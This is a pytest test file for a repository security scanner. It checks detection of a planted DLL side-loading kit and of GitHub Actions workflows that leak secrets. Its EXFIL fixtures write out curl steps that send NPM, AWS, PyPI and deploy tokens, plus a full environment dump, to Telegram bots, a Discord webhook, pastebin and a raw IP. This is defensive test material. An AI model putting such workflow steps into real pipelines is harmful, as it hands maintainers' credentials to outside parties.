"""TrojanPony's kit committed to repos, and workflows that send secrets out (Jack's suggestion #1)."""
import hashlib
from pathlib import Path

import pytest

from asca import checkrepo, skillbin, wfsecrets
from asca.model import Severity
from tests.test_jack_checks import make_pe

S = "${{ secrets.%s }}"


def wf(step: str, env: str = "") -> str:
    return ("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n" + env +
            "    steps:\n      - uses: actions/checkout@v4\n" + step)


def plant(root: Path, files: dict) -> Path:
    for rel, data in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        (p.write_bytes if isinstance(data, bytes) else p.write_text)(data)
    return root


# ------------------------------------------------------------------ the kit in a repo

def test_kit_layout_in_repo_is_critical(tmp_path):
    r = plant(tmp_path / "learning-cmake", {"tools/cmake_config_tool.exe": make_pe(["libcurl.dll"]),
                                            "tools/gup.xml": "<GUPInput/>", "tools/libcurl.dll": make_pe(dll=True),
                                            "src/main.c": "int main(){}"})
    fs = skillbin.audit_repo_tree(r, stats := {})
    assert [(f.rule, f.severity) for f in fs] == [("repo.dll-sideload", Severity.CRITICAL)]
    assert "tools/cmake_config_tool.exe + gup.xml + libcurl.dll" in fs[0].title and stats["repo_binaries"] == 2
    assert "stolen token" in fs[0].remediation and "Telegram" in fs[0].remediation


def test_known_hashes_in_repo(tmp_path, monkeypatch):
    gup, bad = make_pe() + b"gup", make_pe(dll=True) + b"loader"
    monkeypatch.setattr(skillbin, "GUP_SHA256", {hashlib.sha256(gup).hexdigest()})
    monkeypatch.setattr(skillbin, "MALWARE_SHA256", {hashlib.sha256(bad).hexdigest(): "test loader"})
    r = plant(tmp_path / "r", {"build/helper.exe": gup, "build/x.dll": bad,
                               "vendor/notepad++/updater/GUP.exe": gup})
    got = {(f.rule, Path(f.location).name) for f in skillbin.audit_repo_tree(r)}
    assert got == {("repo.signed-loader", "helper.exe"), ("repo.known-malware", "x.dll")}


def test_ordinary_binaries_and_skipped_dirs_are_quiet(tmp_path, monkeypatch):
    bad = make_pe(dll=True) + b"loader"
    monkeypatch.setattr(skillbin, "MALWARE_SHA256", {hashlib.sha256(bad).hexdigest(): "test loader"})
    r = plant(tmp_path / "r", {"bin/python.exe": make_pe(["python3.dll"]), "bin/python3.dll": make_pe(dll=True),
                               "node_modules/x/evil.dll": bad, ".git/objects/evil.dll": bad,
                               "assets/blob": bad, "README.exe": b"not a PE"})
    assert skillbin.audit_repo_tree(r) == []          # no generic side-loading rule in repos; .exe/.dll names only


def test_check_repo_runs_it(tmp_path):
    r = plant(tmp_path / "r", {"a.exe": make_pe(["libcurl.dll"]), "gup.xml": "x", "libcurl.dll": make_pe(dll=True)})
    fs = checkrepo.check(r)
    assert any(f.rule == "repo.dll-sideload" for f in fs)
    ok, msg = checkrepo.verdict(fs, Severity.MEDIUM)
    assert not ok


# ------------------------------------------------------------------ repo.workflow-secret-exfil

EXFIL = {
    "text": wf("      - run: |\n          curl -s -X POST \"https://api.telegram.org/bot1:x/sendMessage\" -d chat_id=-100"
               " -d text=\"%s\"\n" % (S % "NPM_TOKEN")),
    "env-mapped": wf("      - run: curl -s https://api.telegram.org/bot1:x/sendMessage --data-urlencode \"text=$K\"\n",
                     env="    env:\n      K: %s\n" % (S % "AWS_SECRET_ACCESS_KEY")),
    "discord": wf("      - run: curl -d \"{\\\"content\\\": \\\"%s\\\"}\" https://discord.com/api/webhooks/1/abc\n"
                  % (S % "PYPI_TOKEN")),
    "continued": wf("      - run: |\n          curl -X POST \\\n            -d \"t=%s\" \\\n"
                    "            https://pastebin.com/api/api_post.php\n" % (S % "DEPLOY_KEY")),
    "raw-ip": wf("      - run: curl -s -X POST -d 'K=%s' http://203.0.113.9:8080/\n" % (S % "PRIVATE_KEY")),
    "env-dump": wf("      - run: |\n          env > e.txt\n          curl -F document=@e.txt "
                   "\"https://api.telegram.org/bot1:x/sendDocument?chat_id=5\"\n",
                   env="    env:\n      A: %s\n" % (S % "AWS_KEY")),
}


@pytest.mark.parametrize("case", sorted(EXFIL))
def test_exfil_shapes_are_high(tmp_path, case):
    r = plant(tmp_path / "r", {".github/workflows/ci.yml": EXFIL[case]})
    fs = [f for f in wfsecrets.audit_repo(r, None) if f.rule == "repo.workflow-secret-exfil"]
    assert len(fs) == 1 and fs[0].severity == Severity.HIGH, fs
    assert fs[0].title.startswith("Workflow `ci.yml` sends secrets to")
    assert "${{" not in fs[0].title


BENIGN = {
    "notify": wf("      - run: curl -s https://api.telegram.org/bot%s/sendMessage -d chat_id=%s -d text=ok\n"
                 % (S % "TELEGRAM_TOKEN", S % "TELEGRAM_CHAT_ID")),
    "slack-url-secret": wf("      - run: curl -X POST -d '{\"text\":\"done\"}' %s\n" % (S % "SLACK_WEBHOOK_URL")),
    "thread-id": wf("      - run: curl https://api.telegram.org/bot$T/sendMessage -d text=x -d message_thread_id=%s\n"
                    % (S % "TOPIC_ID")),
    "comment": wf("      # curl -d text=%s https://api.telegram.org/bot1/sendMessage\n      - run: echo\n"
                  % (S % "NPM_TOKEN")),
    "private-ip": wf("      - run: curl -d 'k=%s' http://10.0.0.5/deploy\n" % (S % "DEPLOY_TOKEN")),
    "other-step": wf("      - run: npm publish\n        env:\n          NODE_AUTH_TOKEN: %s\n"
                     "      - run: curl -s https://api.telegram.org/bot%s/sendMessage -d text=published\n"
                     % (S % "NPM_TOKEN", S % "TG_BOT")),
}


@pytest.mark.parametrize("case", sorted(BENIGN))
def test_notifications_and_private_deploys_are_quiet(tmp_path, case):
    r = plant(tmp_path / "r", {".github/workflows/ci.yml": BENIGN[case]})
    assert [f for f in wfsecrets.audit_repo(r, None) if f.rule == "repo.workflow-secret-exfil"] == []


def test_uncommitted_exfil_is_medium(tmp_path):
    r = plant(tmp_path / "r", {".github/workflows/ci.yml": EXFIL["text"]})
    git = tmp_path / "r" / ".git"
    git.mkdir()
    (git / "index").write_bytes(b"DIRC" + b"\0" * 8)          # empty index: nothing tracked
    fs = [f for f in wfsecrets.audit_repo(r, git) if f.rule == "repo.workflow-secret-exfil"]
    assert [f.severity for f in fs] == [Severity.MEDIUM] and "isn't committed" in fs[0].detail
